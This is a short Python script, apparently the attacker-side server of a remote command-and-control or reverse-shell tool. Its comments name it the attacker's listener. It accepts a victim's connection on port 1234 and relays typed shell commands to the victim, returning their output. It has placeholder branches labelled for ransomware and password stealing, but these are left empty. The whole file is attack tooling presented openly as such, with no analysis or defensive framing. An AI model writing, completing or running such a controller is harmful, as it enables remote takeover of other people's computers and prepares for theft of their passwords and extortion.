import socket

# Server acts as the attacker
with socket.socket() as soc:
    # Listen on all network interfaces (attacker's machine)
    soc.bind(("0.0.0.0", 1234))
    soc.listen()
    print("Waiting for a connection...")
    client, address = soc.accept()  # Wait for connection from the victim
    print(f"Connection established with {address}")

    command = ""
    while command.lower() != "q":
        command = input("Enter Command>>> ")  # Attacker enters command
        if not command.strip():
            continue 
        if command == "ransomeware":
            #run ransomware
            pass
        elif command == "steal passwords":
            #run password_stealing
            pass
        else:
            client.send(command.encode())  # Send command to victim
        
        # Receive response from the client
        output = client.recv(4096).decode() 
        print(output)
